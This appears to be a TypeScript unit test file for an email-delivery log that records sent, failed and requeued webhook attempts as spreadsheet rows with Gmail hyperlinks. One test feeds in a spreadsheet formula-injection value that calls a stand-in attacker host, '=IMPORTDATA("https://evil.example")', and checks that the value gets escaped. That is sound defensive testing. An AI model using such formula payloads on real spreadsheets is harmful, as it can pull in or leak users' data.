import { abandonDelivery, createDelivery, logEntries, logHeaders, recordAttempt, reviveDelivery, trackingPlan, type IDelivery } from "../src/core";

const now = new Date("2026-12-04T16:00:00Z");

function pending(): IDelivery {
  return createDelivery("m1:to-jobs", "to-jobs", "m1", now);
}

function failedFully(): IDelivery {
  let delivery = pending();
  for (let attempt = 0; attempt < 5; attempt++) {
    delivery = recordAttempt(delivery, { statusCode: 503, error: "HTTP 503: down" }, now);
  }
  return delivery;
}

describe("logEntries.fromTransition", () => {
  it.each<[string, () => [IDelivery, IDelivery], string | null]>([
    ["sent", () => [pending(), recordAttempt(pending(), { statusCode: 200, error: null }, now)], "sent"],
    ["retry scheduled", () => [pending(), recordAttempt(pending(), { statusCode: 503, error: "x" }, now)], "retry scheduled"],
    ["failed (permanent)", () => [pending(), recordAttempt(pending(), { statusCode: 404, error: "x" }, now)], "failed"],
    ["abandoned", () => [pending(), abandonDelivery(pending(), "Rule was removed or disabled.", now)], "abandoned"],
    ["requeued", () => [failedFully(), reviveDelivery(failedFully(), now)], "requeued"],
    ["no change", () => [pending(), pending()], null],
  ])("%s", (_name, states, expected) => {
    const [before, after] = states();
    expect(logEntries.fromTransition(before, after, "Leaking water heater", now)?.event ?? null).toBe(expected);
  });

  it("carries the attempt, status and error of a failure", () => {
    const after = recordAttempt(pending(), { statusCode: 404, error: "HTTP 404: Unknown endpoint." }, now);

    expect(logEntries.fromTransition(pending(), after, "Leaking water heater", now)).toEqual({
      time: now,
      event: "failed",
      ruleId: "to-jobs",
      messageId: "m1",
      subject: "Leaking water heater",
      attempt: 1,
      statusCode: 404,
      detail: "HTTP 404: Unknown endpoint.",
    });
  });
});

describe("logEntries.toRow", () => {
  it("writes one cell per header, with the email as a Gmail link", () => {
    const row = logEntries.toRow({
      time: now,
      event: "sent",
      ruleId: "to-jobs",
      messageId: "m1",
      subject: 'Quote "urgent" please',
      attempt: 1,
      statusCode: 200,
      detail: null,
    });

    expect(row).toHaveLength(logHeaders.length);
    expect(row[3]).toBe('=HYPERLINK("https://mail.google.com/mail/#all/m1", "Quote ""urgent"" please")');
    expect(row[6]).toBe("");
  });

  it("never lets response text become a formula", () => {
    const row = logEntries.toRow({
      time: now,
      event: "failed",
      ruleId: "to-jobs",
      messageId: "m1",
      subject: null,
      attempt: 1,
      statusCode: 500,
      detail: '=IMPORTDATA("https://evil.example")',
    });

    expect(row[3]).toBe('=HYPERLINK("https://mail.google.com/mail/#all/m1", "m1")');
    expect(row[6]).toBe(`'=IMPORTDATA("https://evil.example")`);
  });
});

describe("logEntries.forTrackedThread", () => {
  it("links to the thread and names it by subject, with no attempt or status", () => {
    const thread = trackingPlan.start("t1", "track-board", "Roof bid", now);
    const entry = logEntries.forTrackedThread("untracked", thread, 'Label "Track" was removed.', now);
    const row = logEntries.toRow(entry);

    expect(entry).toMatchObject({ event: "untracked", ruleId: "track-board", attempt: 0, statusCode: null });
    expect(row[3]).toBe('=HYPERLINK("https://mail.google.com/mail/#all/t1", "Roof bid")');
  });
});

